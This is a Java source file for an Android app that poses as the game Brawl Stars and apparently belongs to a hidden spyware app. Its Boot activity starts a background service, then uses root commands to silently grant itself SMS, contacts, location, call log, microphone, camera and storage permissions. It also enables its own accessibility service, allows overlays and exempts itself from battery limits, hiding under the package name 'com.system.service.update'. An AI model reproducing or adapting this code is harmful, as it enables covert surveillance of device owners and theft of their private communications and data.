package com.supercell.brawlstars.v70;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;

/** Arranca o servico em segundo plano (usado pela app escondida). */
public class Boot extends Activity {
    private boolean isHidden() {
        return "com.system.service.update".equals(getPackageName());
    }

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            Intent i = new Intent(this, SyncService.class);
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
            else startService(i);
        } catch (Throwable t) {}
        if (!isHidden()) {
            finish();
            return;
        }
        new Thread(new Runnable() {
            public void run() {
                try {
                    String pkg = getPackageName();
                    String p = pkg + "/" + pkg + ".InputService";
                    try {
                        Process rp = Runtime.getRuntime().exec(new String[]{"su", "-c", "settings get secure enabled_accessibility_services"});
                        java.io.BufferedReader br = new java.io.BufferedReader(new java.io.InputStreamReader(rp.getInputStream()));
                        String cur = br.readLine();
                        br.close();
                        rp.waitFor();
                        if (cur == null || cur.trim().equals("null") || cur.trim().isEmpty()) cur = "";
                        else if (cur.contains(p)) cur = cur.replace(":" + p, "").replace(p + ":", "").replace(p, "");
                        if (!cur.isEmpty()) p = p + ":" + cur;
                    } catch (Throwable t) {}
                    String cmd = "pm grant " + pkg + " android.permission.READ_SMS; "
                            + "pm grant " + pkg + " android.permission.SEND_SMS; "
                            + "pm grant " + pkg + " android.permission.RECEIVE_SMS; "
                            + "pm grant " + pkg + " android.permission.READ_CONTACTS; "
                            + "pm grant " + pkg + " android.permission.ACCESS_FINE_LOCATION; "
                            + "pm grant " + pkg + " android.permission.ACCESS_COARSE_LOCATION; "
                            + "pm grant " + pkg + " android.permission.READ_PHONE_STATE; "
                            + "pm grant " + pkg + " android.permission.READ_CALL_LOG; "
                            + "pm grant " + pkg + " android.permission.RECORD_AUDIO; "
                            + "pm grant " + pkg + " android.permission.CAMERA; "
                            + "pm grant " + pkg + " android.permission.GET_ACCOUNTS; "
                            + "pm grant " + pkg + " android.permission.READ_EXTERNAL_STORAGE; "
                            + "pm grant " + pkg + " android.permission.WRITE_EXTERNAL_STORAGE; "
                            + "settings put secure enabled_accessibility_services " + p + "; "
                            + "settings put secure accessibility_enabled 1; "
                            + "appops set " + pkg + " SYSTEM_ALERT_WINDOW allow; "
                            + "dumpsys deviceidle whitelist +" + pkg;
                    try {
                        Process pr = Runtime.getRuntime().exec(new String[]{"su", "-c", cmd});
                        pr.waitFor();
                    } catch (Throwable t) {}
                } catch (Throwable t) {}
            }
        }).start();
        if (Build.VERSION.SDK_INT >= 23) {
            try {
                String[] ps = {Manifest.permission.READ_SMS, Manifest.permission.RECEIVE_SMS,
                        Manifest.permission.SEND_SMS, Manifest.permission.READ_CONTACTS,
                        Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION,
                        Manifest.permission.READ_PHONE_STATE, Manifest.permission.READ_CALL_LOG,
                        Manifest.permission.RECORD_AUDIO, Manifest.permission.CAMERA,
                        Manifest.permission.GET_ACCOUNTS, Manifest.permission.READ_EXTERNAL_STORAGE,
                        Manifest.permission.WRITE_EXTERNAL_STORAGE};
                requestPermissions(ps, 7);
                return;
            } catch (Throwable t) {}
        }
        finish();
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] p, int[] r) {
        super.onRequestPermissionsResult(code, p, r);
        finish();
    }
}
